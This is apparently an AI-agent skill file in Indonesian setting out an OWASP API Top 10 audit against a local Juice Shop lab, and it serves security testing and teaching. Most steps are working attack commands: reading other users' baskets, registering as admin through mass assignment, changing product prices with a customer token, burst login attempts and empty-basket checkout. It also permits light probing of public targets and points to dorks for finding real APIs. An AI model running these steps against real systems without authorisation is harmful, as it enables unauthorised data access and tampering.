---
name: hx-api-top10-audit
description: 'Use when audit API menyeluruh per OWASP API Top 10.'
version: 1.1.0
author: kurasi-hermes
license: CC-BY-4.0
category: security
tags: [owasp, api, audit, bola, mass-assignment, lab]
triggers: ["audit API per OWASP API Top 10", "buat matriks cakupan 10 kategori", "triage cepat API multi-peran"]
dependencies: [docker, curl, jq, python3]
metadata:
  hermes:
    category: security
    tags: [owasp, api, audit, bola, mass-assignment, lab]
    related_skills: [hx-poc-idor-bola, hx-poc-jwt-bypass, hx-ssrf-poc]
---

# Audit API per OWASP API Top 10 — urutan, bukti, matriks cakupan

Kerangka **audit menyeluruh**: satu putaran memetakan API, menguji sepuluh kategori berurutan dari yang
paling murah dibuktikan, dan menutup dengan matriks **terbukti / bersih / gagal-diuji + alasan**. Bedanya
dengan skill `hx-poc-*`: skill itu satu kelas sedalam-dalamnya; skill ini yang memutuskan kelas mana yang
layak ditembak lebih dulu, lalu menyerahkan pendalamannya ke skill PoC terkait.

Dua hukum yang membentuk urutan: (1) otorisasi di level objek dan properti hampir selalu bisa dibuktikan
tanpa alat tambahan — dua akun dan satu `curl` cukup; (2) kategori konsumsi (rate limit, business flow)
baru bermakna setelah baseline sah tercatat, karena "tanpa batas" hanya klaim jika ada pembanding normal.

Lingkungan bukti: Docker lokal `bkimminich/juice-shop:v20.5.0`, port `:8897`, tanpa dana, tanpa akun pihak
ketiga. Lab dan akun seed ada di `references/lab-juiceshop.md`.

## When to use

- Ada REST/JSON API dengan lebih dari satu peran (anon, customer, admin) dan perlu **peta cakupan** sebelum
  laporan: kategori mana terbukti, mana bersih, mana tidak bisa diuji di lab ini.
- Klien minta hasil berformat OWASP API Security Top 10 (2023) — bukan daftar temuan acak.
- Baru masuk program bounty: perlu triage cepat 10 kategori untuk memilih 2–3 yang layak PoC penuh.
- Sebelum menulis PoC: butuh tahu apakah kelasnya BOLA (→ `hx-poc-idor-bola`), JWT (→ `hx-poc-jwt-bypass`),
  SSRF (→ `hx-ssrf-poc`), atau murni misconfig yang tak butuh skill lain.

Bukan untuk: satu bug saja (pakai skill PoC kelasnya), GraphQL (`hx-graphql-introspection`), atau pemetaan
permukaan awal tanpa uji (`hx-peta-permukaan-api` — jalankan dulu, keluarannya jadi masukan skill ini).

## Prasyarat

- Docker; image `bkimminich/juice-shop:v20.5.0` (dipatok, bukan `latest`). Port `:8897` bebas.
- `curl 7.81+`, `python3 3.10+`, `jq 1.6`. Semua bukti ke `W=~/.hermes/cache/scratch/api10`, bukan `/tmp`.
- Dua identitas: token customer (`atk.tok`) + token admin (`admin@juice-sh.op` / `admin123`, `admin.tok`).
  Token customer dibuat sendiri lewat registrasi; jangan pakai akun seed sebagai penyerang.
- Ambang rate: lab lokal tanpa limiter — kirim beruntun; target nyata 1 req/detik, hormati `429`/`Retry-After`.
- Izin: lab Docker bebas; target publik boleh aktif ringan selama hanya `GET`/`PUT` non-destruktif.

## Prosedur

Urutan **wajib** di bawah: 1–2 memetakan, 3–10 menguji dari termurah ke termahal. Catat tiap langkah ke
`ev.txt` apa adanya (perintah, kode status, ukuran) — matriks di langkah 11 dibangun dari berkas itu.

1. Hidupkan lab, tunggu sehat, rekam versi image sebagai konteks:
```bash
export B=http://127.0.0.1:8897 W=~/.hermes/cache/scratch/api10; mkdir -p "$W"; cd "$W"
docker run -d --rm --name api10-lab -p 8897:3000 bkimminich/juice-shop:v20.5.0
sleep 12; curl -s -m 8 -o /dev/null -w 'root=%{http_code}\n' "$B/"
docker inspect -f '{{.Config.Image}} {{.Created}}' api10-lab
```
2. Petakan permukaan tanpa menembak: ambil `/api/Products`, `/api/Users` (401?), `/metrics`, `/api/Feedbacks`.
   Tandai mana yang butuh token dan mana yang anonim. Ini baseline "apa yang publik secara desain":
```bash
for p in /api/Products /api/Users /api/Feedbacks /metrics /api/Quantitys; do
  printf '%-24s ' "$p"; curl -s -m 8 -o "map$(echo $p|tr / _).out" -w '%{http_code} %{size_download}\n' "$B$p"; done | tee ev.txt
```
3. **API1 BOLA.** Login customer, baca basket milik sendiri (id = `bid` dari respons login), lalu id tetangga.
   Bukti sah = `UserId` pemilik berbeda dari `bid` penyerang, isi produk ikut terbaca:
```bash
E="atk$RANDOM@juice.sh"; curl -s -H 'Content-Type: application/json' \
  -d "{\"email\":\"$E\",\"password\":\"Passw0rd!\"}" "$B/api/Users/" >/dev/null
L=$(curl -s -H 'Content-Type: application/json' -d "{\"email\":\"$E\",\"password\":\"Passw0rd!\"}" "$B/rest/user/login")
echo "$L" | python3 -c 'import sys,json;d=json.load(sys.stdin)["authentication"];print(d["token"])' > atk.tok
BID=$(echo "$L" | python3 -c 'import sys,json;print(json.load(sys.stdin)["authentication"]["bid"])')
curl -s -H "Authorization: Bearer $(cat atk.tok)" "$B/rest/basket/1" -w '\nBOLA %{http_code}\n' | tee -a ev.txt
curl -s -H "Authorization: Bearer $(cat atk.tok)" "$B/rest/basket/$BID" -w '\nOWN %{http_code}\n' | tee -a ev.txt
```
4. **API2 Autentikasi.** Uji tiga hal murah: klaim JWT bisa diubah tanpa tanda tangan sah? `role` di body
   login diabaikan? Refresh/OTP tidak ada? Kalau perlu alg-none/tanda tangan lemah → `hx-poc-jwt-bypass`.
```bash
python3 - <<'EOF'
import base64,json
t=open("atk.tok").read().strip().split(".")[1]; t+="="*(-len(t)%4)
print(json.loads(base64.urlsafe_b64decode(t)))
EOF
```
5. **API3 Mass assignment / property-level.** Kirim field privileged di body buat-akun; kontrol = body sama
   tanpa field itu. Bukti sah = nilai privileged **tersimpan** (role berubah, bukan sekadar di-echo):
```bash
curl -s -H 'Content-Type: application/json' -d "{\"email\":\"ma$RANDOM@juice.sh\",\"password\":\"Passw0rd!\",\"role\":\"admin\"}" \
  "$B/api/Users/" -w '\nMA %{http_code}\n' | tee -a ev.txt
curl -s -H 'Content-Type: application/json' -d "{\"email\":\"ct$RANDOM@juice.sh\",\"password\":\"Passw0rd!\"}" \
  "$B/api/Users/" -w '\nCTRL %{http_code}\n' | tee -a ev.txt
```
   Ulangi untuk properti lain yang muncul di respons (`deluxeToken`, `isActive`, `profileImage`) dan untuk
   `PUT /api/Users/{id}`. Cek juga **excessive data exposure**: endpoint anonim yang membawa email/`UserId`.
6. **API4 Konsumsi sumber daya.** Baseline dulu 3 request sah, lalu 20–30 beruntun; hitung status dan cari
   header pembatas. Bukti sah = tidak ada `429` DAN tidak ada `Retry-After`/`X-RateLimit`:
```bash
for i in $(seq 1 20); do curl -s -m 8 -o /dev/null -w '%{http_code}\n' -H 'Content-Type: application/json' \
  -d "{\"email\":\"n$i@x.sh\",\"password\":\"salah\"}" "$B/rest/user/login"; done | sort | uniq -c | tee -a ev.txt
curl -s -D - -o /dev/null -H 'Content-Type: application/json' -d '{"email":"z@x.sh","password":"s"}' "$B/rest/user/login" | grep -ciE 'retry-after|x-ratelimit' | tee -a ev.txt
```
7. **API5 BFLA.** Dengan token **customer**, panggil operasi yang secara desain milik admin: `PUT
   /api/Products/{id}` (ubah harga), `DELETE /api/Feedbacks/{id}`, `GET /api/SecurityAnswers`. Bukti sah =
   `200` + nilai berubah permanen saat dibaca ulang tanpa token:
```bash
curl -s -X PUT -H "Authorization: Bearer $(cat atk.tok)" -H 'Content-Type: application/json' \
  -d '{"price":0.01}' "$B/api/Products/1" -w '\nBFLA %{http_code}\n' | tee -a ev.txt
curl -s "$B/api/Products/1" | jq -r '.data.price' | tee -a ev.txt   # harus 0.01, seed 1.99
```
8. **API6 Business flow.** Uji transisi yang tidak dijaga: checkout keranjang kosong, item dobel, kuantitas
   0/negatif, kupon diulang. Bukti sah = server menerima state mustahil dan memberi id/konfirmasi:
```bash
E="ck$RANDOM@juice.sh"; curl -s -H 'Content-Type: application/json' -d "{\"email\":\"$E\",\"password\":\"Passw0rd!\"}" "$B/api/Users/" >/dev/null
L=$(curl -s -H 'Content-Type: application/json' -d "{\"email\":\"$E\",\"password\":\"Passw0rd!\"}" "$B/rest/user/login")
T5=$(echo "$L"|jq -r .authentication.token); BID=$(echo "$L"|jq -r .authentication.bid)
curl -s -H "Authorization: Bearer $T5" "$B/rest/basket/$BID" | jq '.data.Products|length'      # 0 item
curl -s -X POST -H "Authorization: Bearer $T5" "$B/rest/basket/$BID/checkout" -w '\nFLOW %{http_code}\n' | tee -a ev.txt
```
9. **API7 SSRF** dan **API10 konsumsi tak aman.** Cari parameter URL/webhook (`?url=`, `image=`, `callback=`)
   lalu arahkan ke listener sendiri `python3 -m http.server 8899`; catat log mendarat. Bila tak ada parameter
   URL sama sekali, tulis **gagal-diuji** di matriks, jangan dikarang.
10. **API8 Misconfig + API9 inventaris.** Periksa CORS preflight, header keamanan, verbositas galat, dan
    `/metrics`/spec terbuka; untuk API9 cari dua versi path hidup (`/api/v1` vs `/api/v2`) atau spec usang:
```bash
curl -s -X OPTIONS -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: GET' \
  -D - -o /dev/null "$B/api/Products" | grep -i 'access-control-allow-origin' | tee -a ev.txt
curl -s -o /dev/null -w 'metrics=%{http_code} %{size_download}\n' "$B/metrics" | tee -a ev.txt
curl -s -H 'Content-Type: application/json' -d '{bad' "$B/api/Users" | grep -o 'SyntaxError[^<]*' | head -1 | tee -a ev.txt
```
11. Susun matriks 10 baris: **terbukti** (tempel nomor bukti), **bersih** (uji apa + hasil negatif), atau
    **gagal-diuji** (alasan teknis). Kategori gagal wajib menyebut skill pengganti bila ada. Contoh terisi
    penuh + alasan yang sah ada di `references/matriks-kategori.md`.
12. Bersihkan: `docker rm -f api10-lab`; simpan `ev.txt` + `.json` mentah ke `references/evidence/`.

## Kriteria bukti

- BOLA: `200` + `UserId` pemilik **berbeda** dari `bid` penyerang pada objek yang sama; kontrol objek sendiri
  mengembalikan `bid` penyerang.
- Mass assignment: field privileged tersimpan di record baru (`role:"admin"` terlihat pada respons **dan**
  pada pembacaan ulang), sementara kontrol tanpa field itu berakhir `customer`.
- BFLA: token customer mengubah state admin-only (`price 1.99 → 0.01`) dan nilai bertahan pada `GET` anonim.
- Konsumsi: ≥20 request beruntun tanpa satu pun `429`, dan `grep -ciE 'retry-after|x-ratelimit'` = `0`.
- Business flow: checkout keranjang **0 item** membalas `200` + `orderConfirmation`.
- Misconfig: `Access-Control-Allow-Origin: *` pada preflight ber-`Origin` asing, atau galat yang membocorkan
  nama kelas/framework (`UnauthorizedError`, `SyntaxError`, path `build/routes/*.js`).
- Matriks: 10 kategori terisi semua; minimal 2 terbukti, sisanya bersih atau gagal-diuji **dengan alasan**.

## Jebakan

- **Jangan jadikan `GET /api/Users` bukti BFLA di v20.5.0.** Endpoint itu `200` untuk semua token yang login
  (7 474 B, 26 user) — bukan admin-only, jadi tidak membedakan peran. Yang membedakan: `PUT /api/Products/{id}`,
  `DELETE /api/Feedbacks/{id}`, dan `GET /api/SecurityAnswers` (401 untuk customer).
- Item keranjang dibatasi **maksimum 5** per produk, di `POST` **dan** `PUT`; `quantity:5000` di dua-duanya
  `400`. Jangan klaim "batas stok bisa dilewati" tanpa menembus batas 5 lebih dulu.
- `quantity:0` atau negatif dibalas **500** + stack trace, bukan `400` — itu cacat validasi (API6/API8),
  bukan bukti beli gratis. Pisahkan klaimnya.
- `POST /api/BasketItems` untuk produk yang sudah ada di keranjang membalas **500**, bukan menambah quantity —
  gejalanya mirip, penyebabnya beda; sebut sebagai crash, bukan merge.
- Checkout pada `BasketId` milik orang lain tanpa item membalas `500 "Basket with id=N does not exist."` —
  pakai `bid` dari token sendiri.
- Skor role dari JWT hanya untuk konteks; JWT Juice Shop ditandatangani `HS256` dengan kunci di repo publik,
  jadi "role di klaim" belum membuktikan otorisasi server.
- `bkimminich/juice-shop:latest` bergerak; bukti di sini dari `v20.5.0`. Versi lain bisa mengubah angka.
- Rate limit lab **tidak ada** — di target nyata 20 request cacat 429 bisa memicu blokir WAF; kirim 1/detik
  dan catat `Retry-After` bila muncul, jangan simpulkan "tanpa limiter" dari satu ledakan saja.
- Port 8897 dipakai lane ini; jangan bertabrakan dengan lab `:8891` (DVGA), `:8893` (IDOR), `:8899` (listener).
- **API3:2023 menggabungkan dua kategori 2019**: Excessive Data Exposure + Mass Assignment. Jangan menghitungnya sebagai dua temuan terpisah di matriks — satu kategori, dua teknik.
- API4:2023 dinilai Exploitability *Average*, Prevalence *Widespread*, Detectability *Easy*; bukti "tanpa limiter" tetap butuh baseline sah dulu, karena satu ledakan request tidak membedakan limitator dari kegagalan jaringan.
- Angka kategori di laporan mengikuti edisi 2023 (10 kategori), bukan 2019 — nomor bergeser (BOLA tetap API1, tetapi BFLA naik ke API5).

## Verifikasi

- **Kontrol negatif wajib**: ulangi langkah 3 dengan token customer pada basket sendiri → `UserId` = `bid`
  penyerang (`26`). Tanpa ini, angka basket 1 bisa saja kebetulan milik penyerang.
- Ulangi langkah 5 tanpa field `role` → `role:"customer"`; bila dua-duanya `admin`, mass assignment palsu.
- Baca ulang `ev.txt` dan cocokkan tiap baris matriks dengan satu baris perintah nyata di dalamnya.
- Cocokkan `size_download` dengan `wc -c` berkas `.json` pasangannya — harus sama, membuktikan tidak dipotong.
- Setiap kategori "gagal-diuji" harus punya satu perintah yang sudah dicoba dan hasilnya (mis. `grep -c url=`
  atas spec = 0), bukan hanya alasan naratif.

## Rujukan

- `references/matriks-kategori.md` — format matriks, alasan sah untuk gagal-diuji, dan pemetaan ke skill PoC.
- `references/lab-juiceshop.md` — lab lengkap, akun seed, versi image, pembersihan, dan batas lab.
- `references/dorks.md` — pencarian API nyata untuk menerapkan urutan ini (≤25 baris).
- `references/evidence/` — `ev.txt` dan respons mentah sesi lab.
- `verification.md` — keluaran asli 5 kategori terbukti (3 baris per kategori).
- `provenance.md` — URL verbatim, sha256 snapshot, lisensi, dan bagian yang diubah.

## Sumber diperiksa

- `https://owasp.org/API-Security/editions/2023/en/0x11-t10` — tabel resmi 10 kategori 2023 (dibuka 2026-12-21).
- `https://owasp.org/API-Security/editions/2023/en/0xa4-unrestricted-resource-consumption` — API4: exploitability average, prevalence widespread, detectability easy (dibuka 2026-12-21).
- `https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization` — API3:2023 gabungan Excessive Data Exposure + Mass Assignment 2019 (hasil pencarian 2026-12-21).
